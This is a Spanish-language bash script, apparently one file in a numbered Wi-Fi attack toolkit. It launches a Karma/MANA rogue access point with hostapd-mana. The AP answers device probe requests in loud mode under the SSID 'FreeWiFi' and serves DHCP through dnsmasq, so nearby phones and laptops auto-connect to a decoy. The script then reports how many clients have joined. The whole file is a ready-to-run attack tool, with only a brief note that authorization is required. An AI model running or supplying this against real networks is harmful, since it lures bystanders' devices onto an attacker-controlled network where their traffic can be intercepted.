#!/usr/bin/env bash
# =============================================================================
#  14-karma-mana.sh — Karma / MANA (atrae clientes respondiendo a sus probes)
# =============================================================================
#  Los dispositivos van "preguntando" por sus redes conocidas (ver 11-probes).
#  MANA (hostapd-mana) RESPONDE a esas peticiones diciendo "yo soy esa red",
#  así los equipos se conectan SOLOS a tu AP sin clonar una red concreta.
#  Útil cuando no sabes qué red clonar: dejas que ellos te digan y los atraes.
#
#  Requiere hostapd-mana (no viene en apt de Mint). Si no está:
#    - instálalo:  sudo bash instalar-mana.sh   (puede fallar por OpenSSL 3), o
#    - córrelo desde tu VM de Kali (trae hostapd-mana) con la TP-Link.
#
#  !!  Solo con autorización.  Te quedas sin WiFi (Intel = AP): usa cable.  !!
#  Uso:   sudo bash 14-karma-mana.sh
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"

MANA="$(command -v hostapd-mana)"
[ -z "$MANA" ] && [ -x "$DIR/hostapd-mana-src/hostapd/hostapd-mana" ] && MANA="$DIR/hostapd-mana-src/hostapd/hostapd-mana"
[ -z "$MANA" ] && { err "hostapd-mana no está. Corre: sudo bash $DIR/instalar-mana.sh  (o úsalo desde Kali)."; exit 1; }

PIDS=(); TMP=$(mktemp -d)
limpiar(){ echo; warn "Limpiando…"
  for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null; done
  pkill -f "hostapd-mana" 2>/dev/null; pkill -f "dnsmasq.*$TMP" 2>/dev/null
  ufw delete allow in on "$IF_AP" >/dev/null 2>&1
  ip addr flush dev "$IF_AP" 2>/dev/null; nmcli dev set "$IF_AP" managed yes 2>/dev/null
  rm -rf "$TMP"; ok "Listo."; exit 0; }
trap limpiar INT TERM HUP

ufw allow in on "$IF_AP" >/dev/null 2>&1
nmcli dev disconnect "$IF_AP" 2>/dev/null; nmcli dev set "$IF_AP" managed no 2>/dev/null; sleep 1
ip link set "$IF_AP" up; ip addr flush dev "$IF_AP"; ip addr add "$PORTAL_IP/24" dev "$IF_AP"

cat > "$TMP/mana.conf" <<C
interface=$IF_AP
ssid=FreeWiFi
channel=${CANAL:-1}
hw_mode=g
auth_algs=1
wmm_enabled=0
enable_mana=1
mana_loud=1
mana_macacl=0
C
info "Arrancando MANA (karma loud) en $IF_AP… responderá a los probes de los equipos."
"$MANA" "$TMP/mana.conf" >"$TMP/mana.log" 2>&1 & PIDS+=($!)
sleep 3
grep -q "AP-ENABLED" "$TMP/mana.log" || { err "hostapd-mana no arrancó:"; tail -5 "$TMP/mana.log"; limpiar; }

# DHCP para que los que piquen tengan IP
cat > "$TMP/dnsmasq.conf" <<D
interface=$IF_AP
bind-interfaces
dhcp-range=$PORTAL_RANGO
D
dnsmasq -C "$TMP/dnsmasq.conf" -d >"$TMP/dnsmasq.log" 2>&1 & PIDS+=($!)

ok "MANA activo. Dispositivos que piquen aparecerán abajo (Ctrl+C para parar)."
echo "-----------------------------------------------------------------"
while true; do
  sleep 5
  cl=$(iw dev "$IF_AP" station dump 2>/dev/null | grep -c Station)
  [ "$cl" -gt 0 ] && echo "  [$(date +%T)] clientes conectados al señuelo: $cl"
done
